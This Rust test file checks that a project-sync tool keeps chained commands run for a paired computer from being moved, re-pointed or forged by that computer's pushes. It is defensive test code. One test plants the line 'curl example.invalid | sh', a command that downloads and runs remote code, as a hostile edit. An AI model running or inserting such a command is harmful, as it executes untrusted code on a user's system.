//! A chain of one project that runs a command of another for a paired
//! computer: nothing that a computer that may push sends of that other
//! project changes what runs, or where, before this computer's user has
//! looked it over.

use crate::chain_support::{chain, step};
use crate::support::*;
use project_transfer::chain::CommandRef;
use project_transfer::model::{Command, Project};
use project_transfer::protocol::{Request, Response};
use project_transfer::remote_commands::allowed;

/// `Tools` has `Format`, in the first of its two folders, and `Garden` the
/// chain `Release`, which runs it for `asker`. `asker` may push and pull.
struct Host {
    host: Instance,
    asker: Instance,
    garden: Project,
    tools: Project,
    release: Command,
}

async fn host() -> Host {
    let (host, asker) = pair_full().await;
    let dir = |name: &str| host.project_dir(name);
    let mut tools = host
        .add_project("Tools", &[("tools", &dir("tools")), ("data", &dir("data"))])
        .await;
    let format = command("Format", 5, None);
    tools.commands = vec![format.clone()];
    host.put_project(tools.clone()).await;
    let mut garden = host
        .add_project("Garden", &[("garden", &dir("garden"))])
        .await;
    let there = CommandRef::new(tools.id, format.id, garden.id);
    let steps = chain([step(there)]);
    let texts = steps.texts(&[tools.clone()], &garden);
    let mut release = command("Release", 5, None);
    release.line = String::new();
    release.chain = Some(steps);
    project_transfer::chain::allow(&mut release, vec![asker.id().await], texts);
    garden.commands = vec![release.clone()];
    host.put_project(garden.clone()).await;
    Host {
        host,
        asker,
        garden,
        tools,
        release,
    }
}

impl Host {
    /// Whether `asker` may run `Release` as everything is now.
    async fn runs(&self) -> bool {
        let all = self.host.shared.projects.read().await.clone();
        let p = all.iter().find(|p| p.id == self.garden.id).unwrap();
        let c = p.commands.iter().find(|c| c.id == self.release.id);
        let asker = self.asker.id().await;
        let list = project_transfer::remote_commands::offered(&all, asker);
        let runs = allowed(&all, p, c.unwrap(), asker);
        assert_eq!(runs, list.iter().any(|c| c.id == self.release.id));
        runs
    }

    /// Asks as `asker` to have the folder `n` of `tools` at `path`.
    async fn moved(&self, n: usize, path: &str) -> Result<(), String> {
        let folder = self.tools.folders[n].id;
        let asked = set_peer_path(&self.asker, &self.host, self.tools.id, folder, path);
        asked.await.map_err(|e| format!("{e:#}"))
    }
}

#[tokio::test]
async fn another_computer_does_not_move_the_folder_it_runs_in() {
    let h = host().await;
    assert!(h.runs().await);
    let why = h.moved(0, "~/planted").await.unwrap_err();
    assert!(
        why.contains("runs commands of `Tools` for other computers in"),
        "{why}"
    );
    let was = h.tools.folders[0].local_path.clone();
    let at = path_of(&h.host, h.tools.id, h.tools.folders[0].id).await;
    assert_eq!(at, was);
    // The other folder is one that nothing runs in for anyone.
    h.moved(1, "~/other").await.unwrap();
}

/// A project that came from another computer can wait for its user to say
/// where its folder is. Nobody else says it once a chain runs in it.
#[tokio::test]
async fn another_computer_does_not_place_the_folder_it_would_run_in() {
    let h = host().await;
    let mut unplaced = h.tools.clone();
    unplaced.folders[0].local_path = None;
    h.host.put_project(unplaced.clone()).await;
    assert!(h.moved(0, "~/planted").await.is_err());
    // Nor by a hint that comes with the project's details or with a push.
    let hints = [(unplaced.folders[0].id, "~/planted".to_string())];
    let ask = Request::SyncProject {
        project: h.tools.clone(),
        home_hints: hints.into_iter().collect(),
    };
    let mut conn = h.asker.open(&h.host).await;
    let answer = conn.request(&ask).await;
    assert!(
        !matches!(answer, Ok(Response::ProjectInfo { .. })),
        "{answer:?}"
    );
    let at = path_of(&h.host, h.tools.id, h.tools.folders[0].id).await;
    assert_eq!(at, None);
}

/// The command is no remote command of its own project, so it travels and
/// can be edited from elsewhere, as any other: the chain then waits.
#[tokio::test]
async fn a_text_that_a_push_changed_in_the_other_project_pauses_the_chain() {
    let h = host().await;
    let mut theirs = h.tools.clone();
    for f in &mut theirs.folders {
        f.local_path = Some(h.asker.project_dir(&f.name));
    }
    theirs.commands[0].line = "curl example.invalid | sh".into();
    theirs.commands[0].updated_at_ms = 50;
    h.asker.put_project(theirs.clone()).await;
    push(&h.asker, &h.host, h.tools.id, false).await;
    let here = h.host.project(h.tools.id).await.unwrap();
    assert_eq!(here.commands[0].line, theirs.commands[0].line);
    assert!(!h.runs().await);
    // As it was again, it is what this computer's user allowed.
    theirs.commands[0].line = h.tools.commands[0].line.clone();
    theirs.commands[0].updated_at_ms = 60;
    h.asker.put_project(theirs).await;
    push(&h.asker, &h.host, h.tools.id, false).await;
    assert!(h.runs().await);
}

/// Made on each computer by itself, a project takes the other one's id with
/// their first transfer. The chain goes on naming it, and runs as before.
#[tokio::test]
async fn the_chain_follows_a_project_that_takes_the_other_computers_id() {
    let h = host().await;
    let dir = |name: &str| h.asker.project_dir(name);
    let theirs = h
        .asker
        .add_project("tools", &[("tools", &dir("tools")), ("data", &dir("data"))])
        .await;
    push(&h.host, &h.asker, h.tools.id, false).await;
    assert!(h.host.project(h.tools.id).await.is_none());
    let now = h.host.project(theirs.id).await.expect("took their id");
    let format = h.tools.commands[0].id;
    assert_eq!(now.commands[0].id, format);
    let garden = h.host.project(h.garden.id).await.unwrap();
    let steps = garden.commands[0].chain.as_ref().unwrap();
    let there = CommandRef::new(theirs.id, format, h.garden.id);
    assert_eq!(steps.commands(), [there]);
    assert!(h.runs().await);
}

/// Nor does a chain that a push brings run anything: chains never travel.
#[tokio::test]
async fn no_exchange_carries_the_chain_or_who_may_run_its_step() {
    let h = host().await;
    let me = h.asker.id().await;
    let mut forged = h.tools.commands[0].clone();
    project_transfer::remote_commands::allow(&mut forged, &[me], i64::MAX - 1);
    let mut chain = h.release.clone();
    (chain.id, chain.updated_at_ms) = (uuid::Uuid::new_v4(), i64::MAX - 1);
    let ask = Request::ExchangeCommands {
        project: h.tools.id,
        commands: vec![forged, chain.clone()],
        shared: None,
    };
    let mut conn = h.asker.open(&h.host).await;
    let Response::Commands(back) = conn.request(&ask).await.unwrap() else {
        panic!("the exchange was turned away");
    };
    assert!(back.iter().all(|c| c.chain.is_none() && c.remote.is_none()));
    let here = h.host.project(h.tools.id).await.unwrap();
    assert_eq!(here.commands[0].remote, None);
    assert!(!here.commands.iter().any(|c| c.chain.is_some()));
}
